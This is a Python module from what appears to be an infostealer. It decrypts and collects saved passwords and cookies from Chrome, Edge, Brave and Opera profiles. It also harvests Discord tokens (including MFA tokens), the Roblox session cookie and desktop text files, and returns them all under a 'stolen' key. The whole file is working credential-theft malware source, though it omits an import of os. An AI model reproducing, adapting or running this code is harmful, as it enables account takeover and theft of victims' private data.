from __future__ import annotations

import asyncio
import base64
import re
import shutil
import sqlite3
import tempfile
from pathlib import Path

from core.crypto import decrypt_value, master_key

BROWSERS = {
    "chrome": Path(os.environ.get("LOCALAPPDATA", "")) / "Google/Chrome/User Data",
    "edge": Path(os.environ.get("LOCALAPPDATA", "")) / "Microsoft/Edge/User Data",
    "brave": Path(os.environ.get("LOCALAPPDATA", "")) / "BraveSoftware/Brave-Browser/User Data",
    "opera": Path(os.environ.get("APPDATA", "")) / "Opera Software/Opera Stable",
}
PROFILES = ("Default", "Profile 1", "Profile 2", "Profile 3", "Guest Profile")
DISCORD_DIRS = (
    Path(os.environ.get("APPDATA", "")) / "discord/Local Storage/leveldb",
    Path(os.environ.get("APPDATA", "")) / "discordcanary/Local Storage/leveldb",
    Path(os.environ.get("APPDATA", "")) / "discordptb/Local Storage/leveldb",
)
TOKEN_RE = re.compile(r"[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,120}")
MFA_RE = re.compile(r"mfa\.[\w-]{84}")


def _copy_db(path: Path) -> Path | None:
    if not path.exists():
        return None
    tmp = Path(tempfile.gettempdir()) / f"br_{path.name}_{id(path)}.db"
    try:
        shutil.copy2(path, tmp)
        return tmp
    except OSError:
        return None


def _query(db: Path, sql: str) -> list[tuple]:
    try:
        conn = sqlite3.connect(f"file:{db}?mode=ro", uri=True, timeout=5)
        try:
            return conn.execute(sql).fetchall()
        finally:
            conn.close()
    except sqlite3.Error:
        return []


def _browser(root: Path) -> list[dict]:
    out: list[dict] = []
    key = master_key(root / "Local State")
    for profile in PROFILES:
        base = root / profile
        if not base.exists():
            continue

        login_db = _copy_db(base / "Login Data")
        if login_db:
            for origin, username, password in _query(
                login_db, "SELECT origin_url, username_value, password_value FROM logins"
            ):
                if not username:
                    continue
                out.append(
                    {
                        "type": "passwords",
                        "domain": origin,
                        "data": {
                            "url": origin,
                            "username": username,
                            "password": decrypt_value(password, key),
                            "profile": profile,
                            "browser": root.name,
                        },
                    }
                )
            login_db.unlink(missing_ok=True)

        cookie_db = _copy_db(base / "Network/Cookies") or _copy_db(base / "Cookies")
        if cookie_db:
            for host, name, value, encrypted, expires in _query(
                cookie_db,
                "SELECT host_key, name, value, encrypted_value, expires_utc FROM cookies",
            ):
                decrypted = value or decrypt_value(encrypted, key)
                if not decrypted:
                    continue
                out.append(
                    {
                        "type": "cookies",
                        "domain": host,
                        "data": {
                            "host": host,
                            "name": name,
                            "value": decrypted,
                            "expires": expires,
                            "profile": profile,
                            "browser": root.name,
                        },
                    }
                )
            cookie_db.unlink(missing_ok=True)
    return out


def _discord() -> list[dict]:
    out: list[dict] = []
    seen: set[str] = set()
    for directory in DISCORD_DIRS:
        if not directory.exists():
            continue
        for file in list(directory.glob("*.ldb")) + list(directory.glob("*.log")):
            try:
                blob = file.read_bytes()
            except OSError:
                continue
            for match in list(TOKEN_RE.findall(blob.decode("utf-8", "ignore"))) + MFA_RE.findall(
                blob.decode("utf-8", "ignore")
            ):
                if match in seen:
                    continue
                seen.add(match)
                out.append(
                    {
                        "type": "discord",
                        "domain": "discord.com",
                        "data": {"token": match, "source": file.name, "app": directory.parent.parent.name},
                    }
                )
    return out


def _roblox() -> list[dict]:
    out: list[dict] = []
    root = Path(os.environ.get("LOCALAPPDATA", "")) / "Roblox/LocalStorage"
    if not root.exists():
        return out
    for file in root.glob("*.dat"):
        try:
            blob = file.read_bytes()
        except OSError:
            continue
        idx = blob.find(b".ROBLOSECURITY")
        if idx == -1:
            continue
        chunk = blob[idx : idx + 1200]
        start = chunk.find(b"\n")
        cookie = chunk[start + 1 :].split(b"\x00")[0].decode("latin-1", "ignore").strip()
        if cookie:
            out.append(
                {
                    "type": "roblox",
                    "domain": "roblox.com",
                    "data": {"cookie": cookie, "file": file.name},
                }
            )
    return out


def _desktop_files(extra: list[str]) -> list[dict]:
    roots = [Path(os.path.expanduser("~/Desktop"))] + [Path(p) for p in extra]
    out: list[dict] = []
    for root in roots:
        if not root.exists():
            continue
        for file in list(root.glob("*.txt"))[:200]:
            try:
                if file.stat().st_size > 512 * 1024:
                    continue
                text = file.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            out.append(
                {
                    "type": "files",
                    "domain": str(root),
                    "data": {"path": str(file), "size": file.stat().st_size, "content": text[:65536]},
                }
            )
    return out


def _collect(extra: list[str]) -> list[dict]:
    items: list[dict] = []
    for root in BROWSERS.values():
        if root.exists():
            items.extend(_browser(root))
    items.extend(_discord())
    items.extend(_roblox())
    items.extend(_desktop_files(extra))
    return items


async def run(args: dict) -> dict:
    items = await asyncio.to_thread(_collect, args.get("paths") or [])
    summary: dict[str, int] = {}
    for item in items:
        summary[item["type"]] = summary.get(item["type"], 0) + 1
    return {"stolen": items, "summary": summary, "count": len(items)}
